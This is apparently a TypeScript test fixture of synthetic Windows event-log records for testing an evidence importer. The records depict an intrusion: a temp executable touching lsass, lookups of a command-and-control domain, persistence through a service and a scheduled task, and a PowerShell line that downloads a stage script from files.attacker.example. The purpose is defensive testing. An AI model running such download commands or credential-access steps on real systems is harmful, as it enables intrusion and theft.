// One Windows event per event id the event importers treat specially, as Winlogbeat writes it.
// importEvidenceLaws.test.ts fails when the importer names an id that has no event here.

export interface WinEvent {
  id: number;
  channel: string;
  data: Record<string, string>;
}

const SYSMON = "Microsoft-Windows-Sysmon/Operational";
const SECURITY = "Security";
const POWERSHELL = "Microsoft-Windows-PowerShell/Operational";
const SHA = `SHA256=${"ab".repeat(32)}`;
const USER = { SubjectUserName: "alice", SubjectDomainName: "ACME" };
const LOGON = {
  ...USER,
  TargetUserName: "mallory",
  TargetDomainName: "ACME",
  LogonType: "3",
  IpAddress: "203.0.113.7",
  IpPort: "51022",
  WorkstationName: "ACME-WS02",
};

/** A script that names a file server, a download address and a hash in its own text. */
export const SCRIPT_TEXT = `$c = New-Object Net.WebClient; $c.DownloadFile('http://files.attacker.example/stage.ps1', 'C:\\Windows\\Temp\\stage.ps1'); ping 198.51.100.23; $h = '${"cd".repeat(32)}'`;
export const SCRIPT_INDICATORS = [
  "http://files.attacker.example/stage.ps1",
  "198.51.100.23",
  "cd".repeat(32),
];

const ev = (id: number, channel: string, data: Record<string, string>): WinEvent => ({ id, channel, data });

export const WINDOWS_EVENTS: readonly WinEvent[] = [
  ev(1, SYSMON, {
    Image: "C:\\Windows\\Temp\\run.exe",
    CommandLine: "run.exe --to 203.0.113.7",
    ProcessId: "4242",
    User: "ACME\\alice",
    Hashes: SHA,
  }),
  ev(3, SYSMON, {
    Image: "C:\\Windows\\Temp\\run.exe",
    SourceIp: "192.0.2.20",
    SourcePort: "50123",
    DestinationIp: "203.0.113.7",
    DestinationPort: "443",
    Protocol: "tcp",
    Initiated: "true",
    User: "ACME\\alice",
  }),
  ev(8, SYSMON, {
    SourceImage: "C:\\Windows\\Temp\\run.exe",
    TargetImage: "C:\\Windows\\System32\\lsass.exe",
    StartModule: "",
  }),
  ev(9, SYSMON, { Image: "C:\\Windows\\Temp\\run.exe", Device: "\\Device\\HarddiskVolume2" }),
  ev(10, SYSMON, {
    SourceImage: "C:\\Windows\\Temp\\run.exe",
    TargetImage: "C:\\Windows\\System32\\lsass.exe",
    GrantedAccess: "0x1010",
  }),
  ev(22, SYSMON, {
    Image: "C:\\Windows\\Temp\\run.exe",
    QueryName: "c2.attacker.example",
    QueryStatus: "0",
    QueryResults: "::ffff:203.0.113.7;",
  }),
  ev(3008, "Microsoft-Windows-DNS-Client/Operational", {
    QueryName: "c2.attacker.example",
    QueryStatus: "0",
    QueryResults: "::ffff:203.0.113.7;",
  }),
  ev(4624, SECURITY, LOGON),
  ev(4625, SECURITY, { ...LOGON, Status: "0xc000006d", SubStatus: "0xc000006a" }),
  ev(4648, SECURITY, {
    ...LOGON,
    TargetServerName: "ACME-DC01",
    ProcessName: "C:\\Windows\\System32\\runas.exe",
  }),
  ev(4688, SECURITY, {
    ...USER,
    NewProcessName: "C:\\Windows\\Temp\\run.exe",
    CommandLine: "run.exe --to 203.0.113.7",
  }),
  ev(4697, SECURITY, { ...USER, ServiceName: "updater", ServiceFileName: "C:\\Windows\\Temp\\run.exe" }),
  ev(4698, SECURITY, { ...USER, TaskName: "\\Updater", TaskContent: "<Command>run.exe</Command>" }),
  ev(4702, SECURITY, { ...USER, TaskName: "\\Updater", TaskContentNew: "<Command>run.exe</Command>" }),
  ev(4769, SECURITY, {
    TargetUserName: "alice@ACME.EXAMPLE",
    ServiceName: "svc-sql",
    IpAddress: "203.0.113.7",
    TicketEncryptionType: "0x17",
  }),
  ev(5156, SECURITY, {
    Application: "\\device\\harddiskvolume2\\windows\\temp\\run.exe",
    SourceAddress: "192.0.2.20",
    SourcePort: "50123",
    DestAddress: "203.0.113.7",
    DestPort: "443",
    Protocol: "6",
    Direction: "%%14593",
  }),
  ev(7045, "System", {
    ServiceName: "updater",
    ImagePath: "C:\\Windows\\Temp\\run.exe",
    StartType: "auto start",
  }),
  ev(4104, POWERSHELL, {
    ScriptBlockText: SCRIPT_TEXT,
    ScriptBlockId: "11111111-2222-3333-4444-555555555555",
  }),
];

export const winlogbeat = (events: readonly WinEvent[], secondsApart = 1): string =>
  JSON.stringify(
    events.map((e, i) => ({
      "@timestamp": new Date(Date.UTC(2026, 4, 14, 12, 0, i * secondsApart)).toISOString(),
      log_name: e.channel,
      computer_name: "ACME-WS01",
      record_number: i + 1,
      event_id: e.id,
      event_data: e.data,
    })),
  );
